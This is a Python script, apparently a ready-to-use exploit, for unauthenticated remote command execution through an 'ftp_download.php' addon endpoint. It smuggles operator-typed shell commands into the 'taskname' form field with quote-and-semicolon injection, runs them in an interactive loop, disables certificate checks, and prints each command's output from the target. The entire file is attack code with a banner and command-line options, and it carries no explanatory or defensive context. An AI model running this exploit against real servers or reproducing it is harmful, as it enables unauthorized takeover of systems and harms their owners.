import re
import textwrap
import requests
import argparse
from multiprocessing.dummy import Pool
import urllib3

urllib3.disable_warnings()


def update(url):
    if 'http' not in url:
        return f'http://{url}'
    else:
        return url

def check(url):
    domain = update(url)
    while 1:
        cmd = input(">>(输入exit退出)")
        if cmd == 'exit':
            break
        domain_l = f'{domain}/web/addons/ftp_download.php'

        data = f'action=create&taskname=";{cmd};"&host=127.0.0.1&user=test&pwd=test&dest_dir=/tmp&schedule=0&lang=en'
        headers = {
            'Content-Type':'application/x-www-form-urlencoded',
            'User-Agent':'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Safari/537.36',
            'Content-Length':str(len(data)),
            'Connection':'close'
        }

        response = requests.post(domain_l, data=data,headers=headers, verify=False, timeout=5)
        response.encoding='utf-8'
        pattern = r'-52\s+(.*?)\s*\{"page'
        match = re.search(pattern,response.text,re.DOTALL)   # 关键：添加 re.DOTALL 修饰符，让 . 匹配换行符
        if response.status_code == 200 and '"success":false' not in response.text:
            print(f"[+]{domain}存在未授权命令执行漏洞")
            if match and match.group(1).strip():
                print(match.group(1))
            else:
                print("命令无法执行")
        else:
            print(f"[-]{domain}不存在未授权命令执行漏洞")
            break


if __name__ == '__main__':
    banner = '''
    _______________.___.    ____.
    \______   \__  |   |   |    |
     |       _//   |   |   |    |
     |    |   \\____   /\__|    |
     |____|_  // ______\________|
            \/ \/                
        '''
    print(banner)
    parser = argparse.ArgumentParser(formatter_class=argparse.RawDescriptionHelpFormatter,
                                     epilog=textwrap.dedent('使用说明: python3 PageMaid_Pyro_WRCE.py -h'))
    parser.add_argument("-u", dest="url", type=str, help="URL")
    args = parser.parse_args()
    check(args.url)